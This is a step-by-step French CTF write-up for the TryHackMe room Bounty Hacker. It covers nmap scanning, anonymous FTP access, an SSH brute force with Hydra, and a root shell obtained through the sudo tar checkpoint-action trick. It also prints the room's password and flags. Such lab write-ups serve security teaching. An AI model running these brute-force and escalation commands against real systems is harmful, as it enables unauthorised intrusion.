# Bounty Hacker — Writeup (TryHackMe)

Documentation pas à pas de la résolution de la room **Bounty Hacker** sur **TryHackMe**.
<img width="594" height="336" alt="image" src="https://github.com/user-attachments/assets/3c71a16e-c3c6-4899-b144-73de8a5dad2a" />

## Informations générales

- **Cible** : `10.130.190.219`
- **OS** : Ubuntu Linux (`Ubuntu 20.04.6 LTS`)
- **Identifiants trouvés** : `lin` / `RedDr4gonSynd1cat3`
- **Flag utilisateur (`user.txt`)** : `THM{CR1M3_SyNd1C4T3}`
- **Flag root (`root.txt`)** : `THM{80UN7Y_h4cK3r}`

---

## 1. Reconnaissance — Scan Nmap

On commence par un scan complet des ports TCP avec détection des versions et scripts par défaut :

```bash
sudo nmap -T5 -sV -p- -sC 10.130.190.219
```

Ports ouverts découverts :
- **`21/tcp`** : `ftp` — `vsftpd 3.0.5` (*Anonymous FTP login allowed*)
- **`22/tcp`** : `ssh` — `OpenSSH 8.2p1 Ubuntu 4ubuntu0.13`
- **`80/tcp`** : `http` — `Apache httpd 2.4.41 (Ubuntu)`

![Scan Nmap complet sur 10.130.190.219](Capture%20d%27%C3%A9cran%202026-12-01%20034554.png)

---

## 2. Énumération FTP (accès anonyme)

On se connecte au service FTP en mode anonyme (`Anonymous`) et on liste les fichiers disponibles :

```bash
ftp 10.130.190.219
```

Deux fichiers sont présents : **`locks.txt`** et **`task.txt`**. On les télécharge localement avec `get`.

![Connexion FTP anonyme et téléchargement de locks.txt](Capture%20d%27%C3%A9cran%202026-12-01%20035006.png)

`locks.txt` contient une liste de mots de passe potentiels :

![Contenu de locks.txt et session FTP](Capture%20d%27%C3%A9cran%202026-12-01%20035213.png)

La lecture de `task.txt` révèle une note signée **`lin`**, nous donnant un nom d'utilisateur potentiel :

```text
1.) Protect Vicious.
2.) Plan for Red Eye pickup on the moon.

-lin
```

![Lecture du fichier task.txt révélant l'utilisateur lin](Capture%20d%27%C3%A9cran%202026-12-01%20035433.png)

---

## 3. Brute-force SSH — Hydra

On utilise **Hydra** avec le nom d'utilisateur `lin` et la wordlist `locks.txt` contre le service SSH :

```bash
hydra -l lin -P locks.txt ssh://10.130.190.219
```

Hydra trouve le mot de passe valide : **`RedDr4gonSynd1cat3`**.

![Brute-force SSH réussi avec Hydra pour l'utilisateur lin](Capture%20d%27%C3%A9cran%202026-12-01%20035654.png)

---

## 4. Accès SSH et flag utilisateur (`user.txt`)

On se connecte en SSH avec les identifiants découverts et on lit `user.txt` dans `~/Desktop` :

```bash
ssh lin@10.130.190.219
cat ~/Desktop/user.txt
```

Flag utilisateur : `THM{CR1M3_SyNd1C4T3}`

![Connexion SSH en tant que lin et lecture de user.txt](Capture%20d%27%C3%A9cran%202026-12-01%20040000.png)

---

## 5. Élévation de privilèges (`sudo /bin/tar`) et flag root (`root.txt`)

On vérifie les commandes exécutables via `sudo` avec `sudo -l` :

```text
User lin may run the following commands on ip-10-130-190-219:
    (root) /bin/tar
```

![Résultat de sudo -l montrant /bin/tar autorisé en tant que root](Capture%20d%27%C3%A9cran%202026-12-01%20040657.png)

On exploite `/bin/tar` (technique GTFOBins via `--checkpoint-action=exec=/bin/sh`) pour obtenir un shell `root`, puis on récupère `/root/root.txt` :

```bash
sudo tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
whoami
find / -name root.txt 2>/dev/null
cat /root/root.txt
```

Flag root : `THM{80UN7Y_h4cK3r}`

![Élévation de privilèges root via tar et lecture de /root/root.txt](Capture%20d%27%C3%A9cran%202026-12-01%20041751.png)
